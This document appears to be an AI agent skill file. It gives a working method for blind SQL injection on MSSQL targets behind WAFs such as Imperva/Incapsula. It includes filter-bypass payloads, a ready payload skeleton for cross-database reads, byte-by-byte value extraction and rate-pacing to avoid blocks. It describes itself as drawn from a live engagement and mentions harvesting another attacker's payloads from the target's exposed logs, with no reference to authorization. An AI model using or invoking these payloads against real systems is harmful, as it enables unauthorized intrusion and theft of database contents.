---
name: waf-mssql-blindsqli
description: "Invoke when a SQL injection point on an MSSQL target is heavily filtered by a WAF (Incapsula/Imperva, WAF+, safeline-class) and classic payloads die: gives the empirically-proven bypass stack (sp_executesql dynamic execution + char() identifier obfuscation + ltrim() to beat declare=char blocking + zero-plaintext FROM + having-based oracle), the reliable 200/302 semantics with double-meaning pitfalls, and a ready payload skeleton for cross-database blind reads (tables/rowcounts/column values). Built from a live Incapsula engagement (UBA valuation-port) where another attacker's tooling template was recovered from app logs and completed into a working reader."
---

# WAF-filtered MSSQL blind SQLi: bypass stack & oracle discipline

Source of technique: a competing sqlmap-style attacker's payloads recovered from
the target's own unauthenticated log endpoint, then extended and empirically
completed in the UBA valuation-port engagement (`evidence/2681/`). Every bypass
and semantics below has positive/negative controls on the live target.

## 0. Recon first (free intel)
- Look for unauthenticated log/telemetry endpoints on the same app (e.g.
  `/logs/RollingFileLog.txt`). They echo raw input -> you learn the competing
  attacker's full payload grammar and progress for free, and which keywords
  their tooling already proved passable.
- Map what the WAF blocks with minimal atomic probes; classify rules by
  positive AND negative control pairs (a 403 alone proves nothing without a
  200/302 sibling that only differs in the suspect token).

## 1. The bypass stack (all proven; compose from these)
- **Dynamic execution** (defeats "select ... from in one shot" signatures):
  `x';declare @p char(30)='sp_'+'executesql';declare @s nvarchar(4000)='<SQL>';exec @p @s--`
- **char() for every identifier/keyword not allowed in plaintext**:
  `ltrim(char(70)+char(82)+char(79)+char(77))` = `FROM`. The request body then
  contains zero plaintext `from` and passes.
- **`declare @x <type>=char(...)` is itself blocked** by some rulesets
  (=char( pattern). Wrap: `=ltrim(char(...))`.
- Also allowed in the @s string: `having`, `top N`, `order by`,
  qualified names `db.dbo.table`, string literals (doubled quotes).
- Blocked even inside @s: `where` (any form/encoding), `and`, bare
  digit=digit (`1=1`), `WAITFOR`, occasional `>=1`/`<>0` instability.

## 2. Oracle semantics (MUST keep straight or readings invert)
- Canonical probe: `select 1/0 where <cond>` -> divide-by-zero error when TRUE.
- Response classes generally: **200 = true OR SQL-error**, **302 = clean run /
  condition FALSE**. 200 is DOUBLE-MEANING (error collides with true).
- Discipline: never trust a lone 200 as "exists". Either
  (a) invert with `NOT <cond>` (true->302 clean) or
  (b) use aggregates via `having count(*)>N` where `>N` false -> 302 is a clean signal,
  and always pair every candidate with a probe that must be FALSE (control).

## 3. Cross-database reads
- `db.dbo.table` three-part names work inside @s when char()-obfuscated.
- Table existence + size: `...' + @f + @t + 'having count(*)>N'` (302 on false).
  Sweep coarse thresholds (0/100/10k); existence = count>0 true.
- Column values (known column): `having max(<col>)>'zzzzzzz'` etc., bisect bytes
  via `ASCII(SUBSTRING(max(<col>),pos,1))` style probes if needed.
- Column enumeration without OBJECT_ID: COL_NAME untrustworthy when OBJECT_ID
  is NULL in-context; prefer dictionary probes with the false-control pattern
  (`having max(<col>)>'zzzzzzz'` FALSE -> 302 = column exists & value smaller),
  then confirm by reading a byte.

## 4. Payload skeleton (working)
```
x';declare @p char(30)='sp_'+'executesql';
declare @f char(8)=ltrim(char(32)+char(102)+char(114)+char(111)+char(109)+char(32));
declare @t char(60)=ltrim(<char-encoded "db.dbo.table ">);
declare @s nvarchar(4000)='select 1/0 '+@f+@t+'having count(*)>100';
exec @p @s--
```
Byte-bisect variant of the tail:
`'... having max('+@c+')>''<ch>'' ...'` (echo @c as a column char-var).

## 5. Pitfalls learned the hard way
- Identifier/table "hits" measured with exists+200 are false positives; exists
  error and exists true are both 200. Use count/having.
- `OBJECT_ID('db.dbo.x')` is NULL in some injection contexts even for real
  objects (permissions/SQL layer); do not gate on it.
- Send probes sequentially with ~1s gaps; rapid bursts draw Imperva RSTs (000)
  and intermittent blanket 403s (retry after backoff, don't conclude rule change).
- Existing rows of a 0-row-match UPDATE still return 302: a 302 alone is NOT
  proof of write; prove writes by reading the value back (invert semantics!).
